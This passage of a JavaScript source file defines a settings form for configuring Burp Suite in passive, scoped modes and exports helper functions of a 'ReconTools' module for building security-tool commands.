                title: 'Burp Suite Passive Builder',
                sections: [
                    { id: 'profile', title: 'Passive Profile', hint: 'Presets', fields: [
                        { type: 'preset', key: 'preset', options: [
                            ['scope-passive', 'Passive proxy · scope only'],
                            ['spider-light', 'Light spider · conservative'],
                            ['passive-audit', 'Passive audit · no crawl'],
                            ['custom', 'Custom'],
                        ]},
                    ]},
                    { id: 'scope', title: 'Scope & Proxy', hint: 'Passive', fields: [
                        { type: 'select', key: 'mode', label: 'Mode', options: [
                            ['passive', 'Passive proxy capture'],
                            ['spider', 'Light spider'],
                            ['audit-passive', 'Passive audit'],
                        ]},
                        { type: 'text', key: 'scopeUrl', label: 'Scope URL', placeholder: 'https://target.example.com' },
                        { type: 'text', key: 'proxyPort', label: 'Proxy port', placeholder: '8080' },
                        { type: 'checkbox', key: 'includeSubdomains', label: 'Include subdomains in scope' },
                        { type: 'text', key: 'targetOverride', label: 'Target override', placeholder: 'Optional URL' },
                    ]},
                ],
            },
        };
        return schemas[toolId] || null;
    }

    function applyPreset(toolId, preset, current) {
        const presets = PRESETS[toolId];
        if (presets && presets[preset]) {
            return normalizeConfig(toolId, { ...presets[preset], preset, targetOverride: current?.targetOverride || '' });
        }
        return normalizeConfig(toolId, { ...current, preset: preset || 'custom' });
    }

    window.ReconTools = {
        TOOL_META,
        TOOL_IDS: Object.keys(TOOL_META),
        PRESETS,
        CATEGORY_ORDER,
        loadConfig,
        saveConfig,
        defaultConfig,
        normalizeConfig,
        resolveTarget,
        validate,
        buildCommand,
        getPanelSchema,
        applyPreset,
        toolsForPhase,
        groupToolsByCategory,
        IP_RE,
        DOMAIN_RE,
    };
})();
